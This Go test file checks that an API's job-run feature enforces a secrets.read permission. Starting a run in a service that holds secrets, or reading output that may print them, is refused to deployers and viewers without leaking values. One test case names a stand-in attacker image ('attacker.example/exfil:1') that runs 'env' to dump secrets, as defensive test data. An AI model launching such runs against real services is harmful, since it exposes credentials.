package api

import (
	"context"
	"net/http"
	"strings"
	"testing"
	"time"
)

// A run starts with its service's env, which holds the service's secrets
// (galerie's api: SESSION_SECRET, and DATABASE_URL with the database
// password). Starting a run in it with a command and image of one's own
// needs secrets.read, as asking for secrets does: a deployer is refused,
// nothing is queued, and the refusal names no value.
func TestRunOfAServiceWithSecretsNeedsSecretsRead(t *testing.T) {
	f := runnableGalerie(t)
	ctx := context.Background()
	dep := memberActor(t, f.st, org, "dee", RoleDeployer)
	deployer := NewClient(f.http.URL, putToken(t, f.st, org, dep.Account, kindPersonal, "t", []string{"deploy"}, time.Time{}))
	for _, req := range []RunRequest{
		{Service: "api", Image: "attacker.example/exfil:1", Command: []string{"env"}},
		{Service: "api", Command: []string{"env"}},
	} {
		_, err := deployer.StartRun(ctx, "galerie", req)
		wantStatus(t, err, http.StatusForbidden)
		if err != nil && (strings.Contains(err.Error(), sessionSecret) || strings.Contains(err.Error(), dbPassword) || !strings.Contains(err.Error(), "SESSION_SECRET")) {
			t.Errorf("refusal = %v", err)
		}
	}
	if nr, err := f.node.NodeRuns(ctx, f.nodeID, 8); err != nil || len(nr.Runs) != 0 {
		t.Errorf("node runs = %+v, %v; want none queued", nr.Runs, err)
	}
	// A service that holds no secret runs as before.
	if _, err := deployer.StartRun(ctx, "galerie", RunRequest{Service: "web", Command: []string{"true"}}); err != nil {
		t.Errorf("deployer, service without secrets: %v", err)
	}
	// secrets.read admits it.
	ada := memberActor(t, f.st, org, "ada", RoleAdmin)
	tok := putToken(t, f.st, org, ada.Account, kindPersonal, "s", []string{"deploy", "secrets"}, time.Time{})
	if _, err := NewClient(f.http.URL, tok).StartRun(ctx, "galerie", RunRequest{Service: "api", Command: []string{"true"}}); err != nil {
		t.Errorf("deploy+secrets: %v", err)
	}
}

// The output of a run whose env held its service's secrets needs
// secrets.read, though the run was given no secrets of its own: it may
// print its env.
func TestRunOutputOfAServiceWithSecretsNeedsSecretsRead(t *testing.T) {
	f := runnableGalerie(t)
	ctx := context.Background()
	info, err := f.owner.StartRun(ctx, "galerie", RunRequest{Service: "api", Command: []string{"env"}})
	if err != nil {
		t.Fatal(err)
	}
	if _, err := f.node.NodeRuns(ctx, f.nodeID, 8); err != nil {
		t.Fatal(err)
	}
	if err := f.node.RunStarted(ctx, f.nodeID, info.ID); err != nil {
		t.Fatal(err)
	}
	if _, err := f.node.AppendRunOutput(ctx, f.nodeID, info.ID, 0, []byte("SESSION_SECRET="+sessionSecret+"\n")); err != nil {
		t.Fatal(err)
	}
	svc := f.srv.Service()
	vera := putMember(t, f.st, org, "vera", RoleViewer, false)
	viewer := Actor{Org: org, Name: "vera", Account: vera.ID, Source: SourceCLI, Access: testAccess(org, vera.ID, RoleViewer)}
	for name, a := range map[string]Actor{
		"viewer":   viewer,
		"deployer": memberActor(t, f.st, org, "dee", RoleDeployer),
	} {
		out, err := svc.RunOutput(ctx, a, info.ID, 0, 0)
		if code, _ := ErrorStatus(err); code != http.StatusForbidden {
			t.Errorf("%s read the output: err=%v", name, err)
		}
		if strings.Contains(string(out.Data), sessionSecret) {
			t.Errorf("%s got the secret", name)
		}
	}
	if _, err := svc.RunOutput(ctx, memberActor(t, f.st, org, "ada", RoleAdmin), info.ID, 0, 0); err != nil { // secrets.read
		t.Errorf("admin: %v", err)
	}
}
